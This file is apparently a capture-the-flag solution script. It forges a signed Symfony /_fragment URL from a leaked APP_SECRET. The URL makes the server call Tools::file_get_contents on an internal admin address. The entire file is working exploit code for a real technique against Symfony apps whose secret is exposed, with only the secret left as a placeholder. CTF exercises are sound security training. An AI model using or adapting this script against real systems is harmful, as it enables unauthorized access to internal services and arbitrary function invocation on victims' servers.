#!/usr/bin/env python3
"""Build the signed Symfony fragment URL for the completed Anime Shop CTF."""

import base64
import hashlib
import hmac
from urllib.parse import quote, quote_plus, urlencode

HOST = "target"
APP_SECRET = "<replace-with-the-secret-recovered-from-profiler>"
PATH = "/admin-dev/_fragment"

attributes = {
    "_controller": "Tools::file_get_contents",
    "url": "http://internal:5000/admin",
    "_anonymous_controller": "1",
    "_route": "_x",
}

query = "?_path=" + quote_plus(urlencode(attributes))
origin_uri = f"http://{HOST}{PATH}{query}"
signature = base64.b64encode(
    hmac.new(
        APP_SECRET.encode(),
        origin_uri.encode(),
        hashlib.sha256,
    ).digest()
)

signed_url = f"https://{HOST}{PATH}{query}&_hash={quote(signature)}"
print(signed_url)
